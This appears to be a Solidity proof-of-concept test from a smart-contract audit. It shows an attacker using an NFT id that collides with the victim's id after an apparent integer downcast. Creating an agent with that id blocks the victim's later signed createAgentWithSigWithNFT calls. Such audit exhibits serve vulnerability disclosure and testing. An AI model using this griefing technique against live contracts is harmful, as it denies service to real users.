// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 attackerPk = 0xA11CE;
        address attacker = vm.addr(attackerPk);
        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);

        uint256 X = 5;
        nft.mint(attacker, X);
        nft.mint(victim, X + 256);

        _attacker(attacker);
        _victim(victim);

        // Probe 1: victim succeeds before attack
        bytes32 pid1 = keccak256("pid1");
        bytes memory sig1 = _sign(victimPk, pid1, "prop", "url");
        bytes memory data1 = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid1, "prop", address(0), "url", sig1, X + 256
        );
        vm.prank(victim);
        (bool okBefore,) = _probe("victimCreate", address(blueprint), data1);
        assertTrue(okBefore, "victim should succeed before attack");

        // Attack: attacker poisons slot X
        bytes32 pidA = keccak256("pidA");
        bytes memory sigA = _sign(attackerPk, pidA, "prop", "url");
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pidA, "prop", address(0), "url", sigA, X);

        // Probe 2: victim's fresh op should revert if downcast exists
        bytes32 pid2 = keccak256("pid2");
        bytes memory sig2 = _sign(victimPk, pid2, "prop", "url");
        bytes memory data2 = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid2, "prop", address(0), "url", sig2, X + 256
        );
        vm.prank(victim);
        (bool okAfter,) = _probe("victimCreate", address(blueprint), data2);
        assertFalse(okAfter, "victim should be blocked after attack");
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        internal
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
